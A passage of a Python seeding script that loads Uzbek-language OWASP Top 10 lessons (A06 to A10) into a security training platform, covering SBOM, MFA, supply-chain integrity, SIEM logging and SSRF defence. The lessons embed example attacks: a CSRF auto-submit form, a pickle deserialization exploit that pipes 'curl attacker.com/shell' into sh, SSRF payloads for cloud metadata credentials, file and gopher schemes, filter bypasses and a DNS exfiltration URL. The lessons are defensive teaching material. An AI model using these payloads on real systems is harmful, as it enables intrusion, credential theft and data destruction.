4. **WAF rule** — request'da `${jndi:` bor bo'lsa bloklash (false-positive'lari bor)
5. **Network egress** — LDAP/RMI outbound connectionlarni bloklash

### Software Composition Analysis (SCA)

SCA asboblari loyihaning har bir paketini **CVE bazasi** bilan solishtiradi:

| Asbob | Til/Ekotizim | Format |
|-------|--------------|--------|
| OWASP Dependency-Check | Java, .NET, Node, Python | OVAL + NVD |
| Trivy | Container, IaC, FS, Git | keng qamrovli |
| OSV-Scanner | OSV.dev (Google) | Go, npm, pip, ... |
| Snyk / Dependabot | SaaS + CI | PR auto-fix |
| Grype | Container + FS | Syft bilan birga |

### SBOM — Software Bill of Materials

**SBOM** — ilovaning "mahsulot yorlig'i". U har bir bog'liqlikning:

- nomi, versiyasi, litsenziyasi
- supplier (kim chiqargan)
- xeshi (reproduzibli)

ro'yxatini mashina o'qiydigan JSON/XML formatida saqlaydi. Ikki standart:

- **SPDX 2.3** (ISO/IEC 5962:2021)
- **CycloneDX 1.5** (OWASP)

US Executive Order 14028 (2021) SBOMni federal software supplierlar uchun **majburiy** qildi.

```bash
# Syft — container tasvirdan SBOM qurish
syft myapp:1.2.3 -o cyclonedx-json > sbom.json

# Grype — SBOMni skanerlash
grype sbom:sbom.json --fail-on high
```

### CVE va CVSS oqimi

```
Tadqiqotchi → CNA (Mitre/vendor) → CVE ID ajratish → NVD analysis → CVSS scoring → public disclosure
```

**Priorizatsiya:** CVSS 9.0+ Critical'larni 48 soatda yamalash; High — 7 kun; Medium — 30 kun.
Bu **patch window** SLA'si CIS Controls v8 — Control 7'da ko'rsatilgan.

### KEV — Known Exploited Vulnerabilities

CISA tomonidan yuritiladigan **aktiv ekspluatatsiya qilinayotgan CVElar** katalogi. Har bir
yozuv majburiy patch deadline bilan keladi. Production'da minimal: KEV ro'yxatidagi har bir
CVEni yamalash.

> **Referens:** CISA *Known Exploited Vulnerabilities Catalog*; NTIA *Framing Software Component
> Transparency*; OWASP Dependency-Check; Snyk *State of Open Source Security*.""",

    7: """## A07:2021 — Identification and Authentication Failures

Parol — birinchi va eng zaif himoya. Bitta ma'lumot sizdirishi (LinkedIn 2012, Adobe 2013,
Collection#1 2019) 8+ milliard kredentsialning brute/stuffing uchun ochiq bo'lishiga olib keldi.

![Credential stuffing + defences](/static/images/rooms/owasp/a07-mfa.svg)

### Credential stuffing vs brute-force

- **Brute-force** — bir usernamega qarshi ko'p parolni sinab ko'rish (`admin:a`, `admin:b`, ...)
- **Credential stuffing** — boshqa saytdan sizdirilgan `user:pass` juftliklarini ikkinchi saytda
  sinab ko'rish (foydalanuvchilar parollarni qayta ishlatadilar)

Stuffing bot'larining hit-rate'i **0.1–2%** — katta auditoriyali saytlar uchun bu 1000+ hisobni
anglatadi.

### MFA (Multi-Factor Authentication) — tipologiya

| Tur | Misol | Kuchi |
|-----|-------|-------|
| **SMS OTP** | telefonga kod | SIM-swap'ga zaif (NIST SP 800-63B bundan voz kechishni tavsiya qiladi) |
| **TOTP** | Google Authenticator, Authy | RFC 6238, 30 soniyali kod |
| **Push** | Duo, Microsoft Authenticator | UX yaxshi, lekin MFA-fatigue attack |
| **FIDO2 / WebAuthn** | YubiKey, Windows Hello, Touch ID | **phishing-resistant**, cryptographic attestation |

FIDO2/WebAuthn — hozirgi oltin standart. Hujumchi parolingizni bilsa ham, hardware kalit
bo'lmasa kirish mumkin emas.

### Parol siyasati — NIST SP 800-63B (2017+)

Eski an'analarga qarshi chiqdi:

- ❌ Kompleks majburiy belgilar (`A!1` ) — **talab qilmang**. Foydalanuvchi `Password1!` yozadi
- ❌ Periyodik parol almashtirish (90 kun) — buzilganlik belgisi bo'lmasa **kerak emas**
- ✓ Minimum **8 belgi** (admin 12+)
- ✓ Maksimum kamida **64 belgi**, barcha ASCII + Unicode
- ✓ **HIBP tekshirgichi** — registration'da parolni pwned DB bilan solishtir
- ✓ Rate-limit + account lockout exponential backoff bilan

### Session management

Autentifikatsiyadan keyin session cookie **uch xususiyat**ga ega bo'lishi kerak:

```http
Set-Cookie: sid=...; Secure; HttpOnly; SameSite=Strict; Path=/; Max-Age=3600
```

| Atribut | Vazifa |
|---------|--------|
| `Secure` | faqat HTTPS orqali yuboriladi |
| `HttpOnly` | JS `document.cookie` orqali o'qilmaydi (XSS himoyasi) |
| `SameSite=Strict` | cross-site GET/POSTda cookie yuborilmaydi (CSRF himoyasi) |

Token rotation — har bir privilege o'zgarishidan keyin session IDni yangilang (fixation'dan himoya).

### CSRF — Cross-Site Request Forgery

Attacker sizning brauzeringiz nomidan bankka so'rov yuboradi:

```html
<!-- evil.com — sizning brauzeringiz bank cookie bilan yuboradi -->
<form action="https://bank.com/transfer" method="POST">
  <input name="to" value="attacker">
  <input name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

Himoya qatlamlari:

1. **SameSite=Strict** cookie (modern brauzerlarda defolt: `Lax`)
2. **CSRF token** (synchronizer token pattern, double-submit cookie)
3. **Origin / Referer header** tekshiruvi
4. **Custom header** (`X-Requested-With: XMLHttpRequest`) — CORS preflight majburlaydi

### Account lockout — DoS vs xavfsizlik balansi

Haddan ortiq qat'iy lockout — DoS vektori: attacker bemalol har bir hisobni bloklash qilishi
mumkin (`admin@bank.com` ni 10 marta noto'g'ri parol bilan kirmasin — 1 soat bloklandi).

Yaxshi kompromiss: **progressive delay** (exponential backoff) + CAPTCHA 5-urinishdan keyin,
lekin ishonchli device fingerprint / IP reputation bilan.

> **Referens:** NIST SP 800-63B *Digital Identity Guidelines* (rev. 3); OWASP *Authentication
> Cheat Sheet*; W3C *Web Authentication (WebAuthn) Level 2*; RFC 6238 *TOTP*.""",

    8: """## A08:2021 — Software and Data Integrity Failures

OWASP Top 10 2021 da yangi. Supply chain attacklari (SolarWinds, Codecov, ua-parser-js, PyPI
typosquatting) tufayli kiritildi.

![Supply chain attack](/static/images/rooms/owasp/a08-supplychain.svg)

### SolarWinds case study (2020)

APT29 (Cozy Bear, SVR) SolarWinds'ning Orion CI pipeline'iga kirib, **signed** artifact
tarkibiga **SUNBURST** backdoor kiritgan. Binarning imzosi haqiqiy edi — chunki u rasmiy
build serverda signlangan. ≈ 18 000 mijoz auto-update orqali backdoorli versiyani olgan;
ular orasida NATO, AQSh Federal agentliklari, Microsoft va boshqalar.

**Saboq:** kodni signlash **yetarli emas**, agar build serveringiz kompromat bo'lsa. Build
jarayonining butunligini ham himoya qilish kerak.

### SLSA (Supply-chain Levels for Software Artifacts)

Google / Linux Foundation loyihasi — supply chain xavfsizligi uchun **to'rt darajali** standart:

| Daraja | Talab |
|--------|-------|
| **SLSA 1** | build process hujjatli + aniqlanadigan (ma'lum manba) |
| **SLSA 2** | version-controlled source + signed provenance |
| **SLSA 3** | isolated, hardened build environment (hermetic) |
| **SLSA 4** | reproducible builds + two-person review |

### Sigstore ekotizimi

**Sigstore** — kodning kriptografik provenance'ini "Let's Encrypt of software signing"
shaklida beradi:

- `cosign` — container / artifact signing
- `rekor` — transparency log (immutable, Merkle tree'li)
- `fulcio` — qisqa-umrli sertifikatlar (OIDC identity bilan)

```bash
# Artefaktni signlash
cosign sign --yes ghcr.io/me/app:1.0.0

# Tekshirish
cosign verify ghcr.io/me/app:1.0.0 \\
  --certificate-identity "https://github.com/me/app/.github/workflows/build.yml@refs/heads/main" \\
  --certificate-oidc-issuer "https://token.actions.githubusercontent.com"
```

### Subresource Integrity (SRI) — CDN ishonchi

```html
<!-- Bank mijozi jQueryni CDNdan yuklaydi. CDN kompromat bo'lsa? -->
<script src="https://cdn.example.com/jquery-3.7.0.min.js"
        integrity="sha384-0bK6yW8hjkp3Uh0NW/+sfUkl6QQHM2c3RLqo4PVv40WVD2xSKPeg7B1CgYzf0wGW"
        crossorigin="anonymous"></script>
```

Brauzer fayl yuklagach, **SHA-384 xeshini** tekshiradi; mos kelmasa — bajarmaydi. Bu CDN
kompromatidan himoya qiladi.

### Insecure deserialization

Deserializatsiya — network/storage'dan olingan **structured data**ni object'ga aylantirish.
Ba'zi formatlar (Python `pickle`, Java `ObjectInputStream`, PHP `unserialize`, Ruby `Marshal`,
.NET `BinaryFormatter`) **ixtiyoriy kod bajarish**ga ruxsat beradi.

```python
# ❌ ASLA userdan kelgan picklega trust qilmang
import pickle, requests
data = requests.get("https://example.com/state").content
state = pickle.loads(data)   # payload __reduce__ orqali RCE
```

**Exploit namunasi:**

```python
import pickle, os
class Exploit:
    def __reduce__(self):
        return (os.system, ("curl attacker.com/shell | sh",))
payload = pickle.dumps(Exploit())
# Bu payload yuborilganda, loadsda `os.system` ishga tushadi
```

### Xavfsiz alternativa — JSON + schema

**JSON**, **Protocol Buffers**, **MessagePack** — format **strukturani** izoh qiladi, lekin
**executable object** yaratmaydi. Qatlamli validation (Pydantic, Zod, JSON Schema) bilan
birga — amaliy xavfsiz.

```python
from pydantic import BaseModel

class Order(BaseModel):
    id: int
    items: list[str]

order = Order.model_validate_json(raw)   # xavfsiz, faqat ma'lumot
```

### CI/CD pipeline himoyasi

- **Pinned dependency versiyalari** (`requirements.txt`, `package-lock.json`, `go.sum`)
- **Verify signatures** yoki checksum yuklashda
- **Dependabot / Renovate** + **Snyk/OSV-Scanner** har PR uchun
- **Branch protection rules** — kodni majburan review qilish
- **OIDC-based secrets** (GitHub Actions + AWS STS) — static kalitlardan voz kechish
- **Audit log** — har bir `git push`, deploy, secret access

> **Referens:** SLSA framework (slsa.dev); Executive Order 14028 on Cybersecurity (US, 2021);
> NIST SP 800-218 *Secure Software Development Framework*; Mandiant — *SUNBURST Analysis*.""",

    9: """## A09:2021 — Security Logging and Monitoring Failures

**IBM *Cost of a Data Breach Report 2024***: buzilishni aniqlashga o'rtacha **204 kun** (MTTI)
sarflanadi. Buning bosh sababi — yetarli bo'lmagan logging va monitoring.

![SOC detection stack](/static/images/rooms/owasp/a09-soc.svg)

### Nima log qilinsin — OWASP tavsiyasi

| Kategoriya | Namuna |
|-----------|--------|
| **Auth events** | login success/fail, MFA enrollment, password reset |
| **Access control** | 403 Forbidden, privilege elevation |
| **Input validation** | bloklangan payloadlar (WAF, RASP) |
| **Integrity** | FIM alerts, git signature verification fails |
| **Data events** | katta hajmdagi eksport, sensitiv PII kirishi |
| **System events** | service start/stop, config change, cert expire |

Har bir event **kamida** shuni o'z ichiga olishi kerak:

- timestamp (ISO 8601 UTC bilan)
- event type / event ID
- user / session ID
- src IP, User-Agent, device fingerprint
- resource affected
- outcome (success/fail)

### Nima log QILINMASIN

- **Parollar** (hashlangan bo'lsa ham)
- **Session tokenlar** (cookie content)
- **TLS xususiy kalitlar, HSM PIN**
- **Credit card, SSN, passport** (PCI-DSS, GDPR talablariga qarshi)
- Payloadlar agar ular sensitiv ma'lumot o'z ichiga olsa

### SIEM arxitekturasi

```
[Sources] ──syslog/filebeat/OTLP──▶ [Ingest] ──parse/enrich──▶ [Storage] ──query──▶ [Analyst/SOAR]
                                         │
                                         └─▶ [Correlation] ──match rules──▶ [Alerts]
```

Wazuh bu stackni **yagona open-source** platformada beradi. Alternativalar:

- **Elastic Security** (ELK + Detection Engine) — commercial + Apache 2.0
- **Splunk Enterprise Security** — high-end commercial
- **Microsoft Sentinel** — Azure-native cloud SIEM
- **Grafana Loki + Mimir** — logging & metrics, alertlar uchun alohida
- **OpenSearch + Sigma rules** — DIY SIEM

### Detection-as-Code — Sigma

**Sigma** — SIEM-neutral detection rule format (YAML). Bir ruleni har qanday SIEMga convert qilish mumkin:

```yaml
title: SSH Brute-Force Attempt
id: a1b2c3d4-...
status: stable
description: Detects repeated SSH authentication failures
logsource:
  product: linux
  service: sshd
detection:
  sel:
    message|contains: 'Failed password'
  timeframe: 2m
  condition: sel | count() by srcip > 8
level: high
tags:
  - attack.t1110
```

Sigma → Wazuh XML, → Splunk SPL, → Elastic EQL konvertorlari mavjud.

### Log retention — complinan talablari

| Standart | Retention |
|----------|-----------|
| PCI-DSS 4.0 §10.7 | **1 yil** (3 oy online, 9 oy archived) |
| HIPAA | 6 yil (ma'lumotlar bilan bog'liq loglar) |
| ISO 27001 A.12.4 | risk-based, kamida 6 oy |
| GDPR | "minimal zarur muddat" — balansli yondashuv |

### SOC darajalari va metrikalar

| Tier | Rol |
|------|-----|
| **T1** (triage) | alertlarni saralash, false-positive filter |
| **T2** (investigation) | to'liq incident qurish, root-cause analysis |
| **T3** (threat hunt) | hypothesis-based aktiv izlash, yangi detection yaratish |
| **IR / DFIR** | forensic, containment, eradication |

Muhim KPIlar:

- **MTTI (Mean Time to Identify)** — birinchi log → alert generation
- **MTTD (Mean Time to Detect)** — alert → investigation start
- **MTTR (Mean Time to Respond)** — detection → containment
- **Alert precision** — true positives / all alerts (alert fatigue'ga qarshi)

### Active Response — Wazuh

Wazuh alertdan keyin **avtomatik javob** bera oladi:

```xml
<active-response>
  <command>firewall-drop</command>
  <location>local</location>
  <rules_id>5712</rules_id>   <!-- SSH brute-force -->
  <timeout>600</timeout>         <!-- 10 min IP blok -->
</active-response>
```

Bu esa **SOAR** (Security Orchestration, Automation & Response) klassi — alertdan containment'gacha bir-necha sekundda.

> **Referens:** IBM *Cost of a Data Breach Report 2024*; MITRE ATT&CK; Sigma HQ (SigmaHQ/sigma);
> Wazuh *Active Response* manual; NIST SP 800-61r2 *Incident Handling Guide*.""",

    10: """## A10:2021 — Server-Side Request Forgery (SSRF)

Server userdan kelgan URL'ni **o'zi fetch** qilishi — bu SSRF'ning asos sababi. Hujumchi
server orqali **ichki tarmoq, metadata xizmatlari, lokal fayllar**ni o'qishi mumkin.

![SSRF cloud metadata](/static/images/rooms/owasp/a10-ssrf.svg)

### Klassik misol — PDF generatsiyasi

```python
# ❌ VULNERABLE — user URL'ni fetch qilish
@app.post("/pdf")
def make_pdf(url: str):
    html = requests.get(url).text   # ← SSRF sink
    return render_pdf(html)
```

Attacker yuboradi: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`
Javob — AWS EC2 rol uchun **vaqtinchalik AWS kalitlari** (AKIA..., SecretAccessKey, Token).

### Kritik metadata endpointlar

| Cloud | Metadata URL |
|-------|-------------|
| **AWS EC2 IMDSv1** | `http://169.254.169.254/latest/meta-data/` |
| **Azure IMDS** | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (header: `Metadata: true`) |
| **GCP** | `http://metadata.google.internal/computeMetadata/v1/` (header: `Metadata-Flavor: Google`) |
| **DigitalOcean** | `http://169.254.169.254/metadata/v1/` |
| **K8s service account** | `https://kubernetes.default.svc/api/v1/...` (token in `/var/run/secrets`) |

**Capital One 2019 breach** — SSRF + IMDSv1 orqali AWS kalitlarni olib, 106 mln mijozni buzgan.
Bu A10'ning eng yirik maqsad vektori.

### SSRF filter-bypass texnikasi (quruq fakt)

Attackerlar oddiy bloklarni quyidagicha chetlab o'tadilar:

| Usul | Namuna |
|------|--------|
| IP-ning alternativ yozuvi | `http://2130706433/` (= `127.0.0.1` decimal) |
| Octal | `http://0177.0.0.1/` |
| IPv4-mapped IPv6 | `http://[::ffff:127.0.0.1]/` |
| DNS rebinding | DNS response TTL=0 bilan birinchi query `1.1.1.1`, keyingi `127.0.0.1` |
| URL parsing farqlari | `http://evil.com@169.254.169.254/` — ba'zi kutubxonalar hostni xato parse qiladi |
| Redirect chain | `https://shortener/abc` → 302 → `http://169.254.169.254` |

### Himoya qatlamlari

1. **Egress tarmoq nazorati** — app server'dan `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`,
   `127.0.0.0/8`, `169.254.0.0/16` ga chiqish firewall'da bloklansin
2. **URL allowlist** — faqat ma'lum domenlar (`cdn.trusted.com`, `images.example.com`)
3. **DNS resolution + validation** (TOCTOU-safe):

```python
import socket, ipaddress
def is_safe(url):
    host = urlparse(url).hostname
    ip = socket.gethostbyname(host)    # DNS resolve
    addr = ipaddress.ip_address(ip)
    if addr.is_private or addr.is_loopback or addr.is_link_local:
        return False
    return True
```

**Lekin** — **TOCTOU race**: DNS ikkinchi so'rov boshqa IP qaytarishi mumkin (DNS rebinding).
Xavfsizroq: resolve qilingandan keyin HTTPS mijozga **IP ni qo'ldan berish** (`Host:` header'ni
saqlab qolgan holda) — yoki `curl --resolve` mexanizmi.

4. **Response filtering** — noaniq content-type'larni bloklash, response size limit
5. **Separate egress proxy** — Squid + URL whitelist, app server'da `HTTP_PROXY` env
6. **IMDSv2** — AWS IMDSv2 `PUT /latest/api/token` bilan sessiya tokenini majburlaydi;
   shuningdek `hop-limit=1` — faqat bitta network hopda ishlaydi

### Blind SSRF va DNS exfiltration

Agar server javobni foydalanuvchiga qaytarmasa ham, **DNS so'rovlari** orqali
ma'lumotni exfiltrate qilish mumkin:

```
http://$(whoami).attacker.tld/
```

Server DNS resolve qiladi → `alice.attacker.tld` — attacker log'ida `alice` ko'rinadi.
Burp Collaborator, interactsh — bu tip attackni aniqlash asbobi.

### file:// — mahalliy fayl o'qishga urinish

Ba'zi HTTP mijozlari (libcurl, PHP stream wrappers) `file://`, `gopher://`, `dict://`
schemelarini qo'llab-quvvatlaydi:

```
?url=file:///etc/passwd          ← lokal fayl
?url=gopher://127.0.0.1:6379/_FLUSHALL  ← Redis'ga TCP payload
?url=dict://127.0.0.1:11211/stats  ← memcached
```

Himoya: URL scheme allowlist — faqat `https` (ixtiyoriy `http`) ni qabul qil.

> **Referens:** OWASP *SSRF Prevention Cheat Sheet*; Orange Tsai — *A New Era of SSRF* (Black Hat
> USA 2017); Capital One breach post-mortem; AWS *IMDSv2* documentation.""",
}


def main():
    wazuh = Room.objects.get(slug="wazuh-ctf")
    owasp = Room.objects.get(slug="owasp-top10")

    for order, body in WAZUH.items():
        t = wazuh.tasks.get(order=order)
        t.description = body
        t.save(update_fields=["description"])
        print(f"[wazuh] task {order} '{t.title}' updated — {len(body)} chars")

    for order, body in OWASP.items():
        t = owasp.tasks.get(order=order)
        t.description = body
        t.save(update_fields=["description"])
        print(f"[owasp] task {order} '{t.title}' updated — {len(body)} chars")


main()
